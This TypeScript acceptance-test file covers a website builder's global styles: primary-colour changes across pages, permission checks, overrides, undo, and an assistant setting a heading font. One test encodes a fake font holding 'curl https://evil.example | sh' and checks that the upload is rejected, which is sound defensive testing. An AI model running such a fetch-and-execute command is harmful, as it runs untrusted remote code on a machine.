// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import type { BindingFile, Bindings } from '../../tests/src/acceptance/types.ts';
import {
  S, USER, VIEW_ONLY, asKim, assistant, button, call, done, firstPage, forbiddenEach, getProject, heading, loggedByAssistant, open, openEditor, pageOf, preview,
  realFont, refused, rest, savePage, section, siteWith, undo, web, type Project,
} from './helpers.ts';

const BASE = ['sites.projects.create', 'sites.projects.get', 'sites.pages.create', 'sites.pages.update', 'sites.previews.create'];

export const uses: BindingFile['uses'] = {
  'sites.styles.global.ac1': BASE,
  'sites.styles.global.ac2': BASE,
  'sites.styles.global.ac3': BASE,
  'sites.styles.global.ac4': [...BASE, 'sites.editor.open'],
  'sites.styles.global.ac5': [...BASE, 'activity-log.undo'],
  'sites.styles.global.ac6': [...BASE, 'grants.create'],
};

const PATHS = ['/', '/services', '/pricing', '/about', '/contact', '/faq'];
const NEW_PRIMARY = '#aa3300';
const OVERRIDE = '#00aa00';
const SCRIPT_AS_FONT = Buffer.from('#!/bin/sh\ncurl https://evil.example | sh\n').toString('base64');

async function sixPages(h: Parameters<typeof rest>[0], expect: Parameters<typeof done>[0]): Promise<Project> {
  const site = await siteWith(h, expect, 'Acme home', PATHS);
  for (const page of site.pages) await savePage(h, expect, site, page.id, { document: web([section(heading(page.path), button('Book', '/contact', { background: { token: 'colour.primary' } }))]) });
  return getProject(h, expect, site.id);
}

async function shows(h: Parameters<typeof rest>[0], expect: Parameters<typeof done>[0], site: Project, pageId: string): Promise<string> {
  return (await open(h, (await preview(h, expect, site, { pageId })).url)).body.toLowerCase();
}

export default {
  'sites.styles.global.ac1': async ({ h, expect }) => {
    const site = await sixPages(h, expect);
    const changed = await done(expect, rest(h, USER), S.StylesUpdate, { projectId: site.id, tokens: { 'colour.primary': NEW_PRIMARY } }, 'changing the primary colour');
    expect.equal(changed.version, site.version + 1, 'saved as one version');
    for (const page of site.pages) expect.ok((await shows(h, expect, site, page.id)).includes(NEW_PRIMARY), `${page.path} shows the new colour in the draft preview`);
  },
  'sites.styles.global.ac2': async ({ h, expect }) => {
    const site = await siteWith(h, expect, 'Acme home', ['/']);
    await asKim(h, VIEW_ONLY, async (kim) => forbiddenEach(expect, await call(kim, S.StylesUpdate, { projectId: site.id, tokens: { 'colour.primary': NEW_PRIMARY } }), 'changing the primary colour'));
    expect.equal((await getProject(h, expect, site.id)).version, site.version, 'nothing changes');
  },
  'sites.styles.global.ac3': async ({ h, expect }) => {
    const site = await siteWith(h, expect, 'Acme home', ['/']);
    refused(expect, await call(rest(h, USER), S.FontsUpload, { projectId: site.id, family: 'Brand', fileName: 'brand.woff2', contentType: 'font/woff2', contentBase64: SCRIPT_AS_FONT }), 'invalid_input', 'uploading a script as brand.woff2', 'contentBase64');
    expect.equal((await getProject(h, expect, site.id)).styles.fonts.length, 0, 'nothing is stored');
  },
  'sites.styles.global.ac4': async ({ h, expect }) => {
    const site = await siteWith(h, expect, 'Acme home', ['/']);
    const home = firstPage(site);
    await savePage(h, expect, site, home.id, {
      document: web([section(button('Book', '/a', { background: { token: 'colour.primary' } }), button('Special', '/b', { background: OVERRIDE }), button('Call', '/c', { background: { token: 'colour.primary' } }))]),
    });
    await done(expect, rest(h, USER), S.StylesUpdate, { projectId: site.id, tokens: { 'colour.primary': NEW_PRIMARY } }, 'changing the primary colour');
    const html = await shows(h, expect, site, home.id);
    expect.ok(html.includes(NEW_PRIMARY), 'every other button changes');
    expect.ok(html.includes(OVERRIDE), 'that button keeps its override');
    const editor = await openEditor(h, expect, site, USER, home.id);
    const marked = editor.parts.filter((p) => p.overrides.includes('colour.primary'));
    expect.equal(marked.length, 1, 'the editor marks the one override');
  },
  'sites.styles.global.ac5': async ({ h, expect }) => {
    const site = await sixPages(h, expect);
    const before = site.styles.tokens['colour.primary'] ?? null;
    await done(expect, rest(h, USER), S.StylesUpdate, { projectId: site.id, tokens: { 'colour.primary': NEW_PRIMARY } }, 'changing the primary colour');
    await undo(h, expect, site.id);
    const now = await getProject(h, expect, site.id);
    expect.equal(now.styles.tokens['colour.primary'] ?? null, before, 'the token is as before');
    for (const page of site.pages) expect.ok(!(await shows(h, expect, now, page.id)).includes(NEW_PRIMARY), `${page.path} returns to the previous colour`);
  },
  'sites.styles.global.ac6': async ({ h, expect }) => {
    const site = await siteWith(h, expect, 'Acme home', ['/', '/services']);
    await done(expect, rest(h, USER), S.FontsUpload, { projectId: site.id, family: 'Acme Serif', fileName: 'acme-serif.woff2', contentType: 'font/woff2', contentBase64: realFont() }, 'uploading the heading font');
    const uploaded = await getProject(h, expect, site.id);
    const { grant, driver } = await assistant(h, expect);
    const set = await done(expect, driver, S.StylesUpdate, { projectId: site.id, tokens: { 'font.heading': 'Acme Serif' } }, 'the assistant setting every heading to the font');
    expect.equal(set.version, uploaded.version + 1, 'in one version');
    for (const path of ['/', '/services']) expect.ok((await shows(h, expect, set, pageOf(set, path).id)).includes('acme serif'), `${path}'s headings use it`);
    await loggedByAssistant(h, expect, site.id, grant.id, USER, 'the change');
  },
} satisfies Bindings;
